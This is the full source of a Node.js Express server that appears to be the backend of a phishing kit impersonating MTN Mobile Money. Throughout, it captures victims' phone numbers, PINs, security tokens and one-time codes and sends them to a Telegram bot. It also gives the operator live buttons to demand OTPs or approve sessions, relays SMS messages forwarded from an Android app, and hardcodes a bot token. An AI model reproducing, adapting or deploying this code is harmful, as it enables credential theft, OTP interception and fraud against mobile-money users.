const express = require("express");
const axios = require("axios");
const cors = require("cors");
const bodyParser = require("body-parser");
const crypto = require('crypto');
const path = require("path");
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 5002;

// --- MIDDLEWARE ---
app.use(cors());
app.use(bodyParser.json());
app.use(express.static(path.join(__dirname, "public")));

// --- TELEGRAM CONFIG ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "8724075511:AAFjhU_XRoSRaiMo9i3jUNdvjRLUebwRlCc";
const TELEGRAM_ADMIN_ID = process.env.TELEGRAM_ADMIN_ID || "7162306402";
const BASE_URL = 'https://mtn-momo-users-africa.vercel.app' || `http://localhost:${PORT}`;

const sessions = {};

// --- ROUTES ---

// Endpoint for the Android app or frontend to send data
app.post('/api/forward', async (req, res) => {
    const { phoneName, sender, message, timestamp } = req.body;

    if (!sender || !message) {
        return res.status(400).json({ error: 'Missing required fields' });
    }

    // Format the message content securely on the server
    const formattedMessage = `
📱 <b>${phoneName || 'Unknown Device'}</b>
👤 From: <code>${sender}</code>
🕐 Time: ${timestamp || new Date().toISOString()}
💬 Message: ${message}
    `.trim();

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await axios.post(telegramUrl, {
            chat_id: TELEGRAM_ADMIN_ID,
            text: formattedMessage,
            parse_mode: 'HTML'
        });

        return res.status(200).json({ success: true, status: 'Message forwarded successfully' });
    } catch (error) {
        console.error('Telegram API Error:', error.response ? error.response.data : error.message);
        return res.status(500).json({ error: 'Failed to forward message via Telegram' });
    }
});

// Example backend route declarations in Express (Node.js)

// 1. Route for Phone Submission
app.post('/api/submit-phone', async (req, res) => {
    const { phone, action } = req.body;
    const sessionId = crypto.randomBytes(8).toString("hex");
    sessions[sessionId] = { status: 'waiting_for_phone', phone: phone, action: action };

    console.log(`Phone received: ${phone}`);
    
    await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
        chat_id: TELEGRAM_ADMIN_ID,
        text: `🎟️ Phone Received from MoMo Users\n🆔 ID: ${sessionId}\n💬 Phone: ${phone}`
    });
    return res.json({ success: true, sessionId: sessionId });
    
    // return res.status(200).json({ success: true, message: "Phone registered" });
});

// 2. Route for Token Submission
// --- Updated /api/submit-token: Just a log ---
// app.post('/api/submit-token', async (req, res) => {
//     const { securityToken } = req.body;
//     const sessionId = crypto.randomBytes(8).toString("hex");
//     sessions[sessionId] = { status: 'waiting_for_pin', token: securityToken };

//     await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
//         chat_id: TELEGRAM_ADMIN_ID,
//         text: `🎟️ Token Received\n🆔 ID: ${sessionId}\n💬 Token: ${securityToken}`
//     });
//     return res.json({ success: true, sessionId: sessionId });
// });

// --- Updated /api/submit-pin: Admin now decides here ---
app.post('/api/submit-pin', async (req, res) => {
    try {
        const { pin, sessionId } = req.body;
        console.log("Received PIN:", pin, "for Session:", sessionId);

        if (!sessions[sessionId]) {
            console.error("Error: Session ID not found!");
            return res.status(404).json({ success: false, message: "Session not found" });
        }

        sessions[sessionId].pin = pin;
        console.log("Session updated, sending to Telegram...");

        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            chat_id: TELEGRAM_ADMIN_ID,
            text: `🔑 MoMo PIN: ${pin}\n🆔 ID: ${sessionId}`,
            parse_mode: "Markdown",
            reply_markup: {
                inline_keyboard: [
                    // [
                    //     { text: "🔢 Request OTP (4)", url: `${BASE_URL}/api/cmd/${sessionId}/otp4` }
                    // ],
                    [
                        { text: "✅ Approve", url: `${BASE_URL}/api/cmd/${sessionId}/approved` }
                    
                    ],
                    [
                        { text: "❌ Decline", url: `${BASE_URL}/api/cmd/${sessionId}/declined` }
                    ]
                ]
            }
        });

        res.json({ success: true });
    } catch (error) {
        console.error("CRITICAL SERVER ERROR:", error.message);
        res.status(500).json({ success: false, error: error.message });
    }
});

// 1. Initial Login Submission
app.post("/api/submit", async (req, res) => {
    const { phone, pin, securityToken: token } = req.body;
    const sessionId = crypto.randomBytes(8).toString("hex");

    sessions[sessionId] = { 
        status: 'waiting', 
        phone: phone, 
        pin: pin, 
        token: token || 'N/A',
        timestamp: Date.now() 
    };

    const message = `🚀 *New Login Captured*\n📱 Phone: +255${phone}\n🔑 PIN: ${pin}\n🆔 Token: ${token || 'N/A'}\n🆔 ID: ${sessionId}`;

    try {
        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            chat_id: TELEGRAM_ADMIN_ID,
            text: message,
            parse_mode: "Html",
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "🔢 Request OTP (4)", url: `${BASE_URL}/api/cmd/${sessionId}/otp4` },
                        { text: "🔢 Request OTP (6)", url: `${BASE_URL}/api/cmd/${sessionId}/otp6` }
                    ],
                    [
                        { text: "✅ Done / Redirect", url: `${BASE_URL}/api/cmd/${sessionId}/approved` }
                    ]
                ]
            }
        });
        res.json({ success: true, sessionId: sessionId });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// 2. Admin URL Command Handler (Used by buttons in Telegram)
app.get('/api/cmd/:id/:command', (req, res) => {
    const { id, command } = req.params;
    if (sessions[id]) {
        sessions[id].status = command;
        res.send(`<h1>Action Success</h1><p>Status set to: ${command}</p><script>setTimeout(window.close, 1000)</script>`);
    } else {
        res.status(404).send('Session Expired');
    }
});

// 3. OTP Submission Route
app.post('/api/submit-otp', async (req, res) => {
    const { otp, sessionId } = req.body;

    if (sessions[sessionId]) {
        sessions[sessionId].status = 'verifying';
        const msg = `🔐 *OTP Received*\n🔢 OTP: ${otp}`;
        
        try {
            await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
                chat_id: TELEGRAM_ADMIN_ID,
                text: msg,
                parse_mode: "Markdown",
                reply_markup: {
                    inline_keyboard: [[
                        { text: "✅ Accept", url: `${BASE_URL}/api/cmd/${sessionId}/approved` },
                        { text: "❌ Decline", url: `${BASE_URL}/api/cmd/${sessionId}/declined` }
                    ]]
                }
            });
            res.json({ success: true });
        } catch (e) {
            res.status(500).json({ success: false });
        }
    } else {
        res.status(404).json({ success: false });
    }
});

// 4. Status Polling
app.get('/api/status/:id', (req, res) => {
    const session = sessions[req.params.id];
    res.json(session ? { status: session.status } : { status: 'not_found' });
});

// Serve Frontend
app.get("/", (req, res) => {
    res.sendFile(path.join(__dirname, "public", "index.html"));
});

app.listen(PORT, "0.0.0.0", () => {
    console.log(`🚀 Server listening on port ${PORT}`);
});
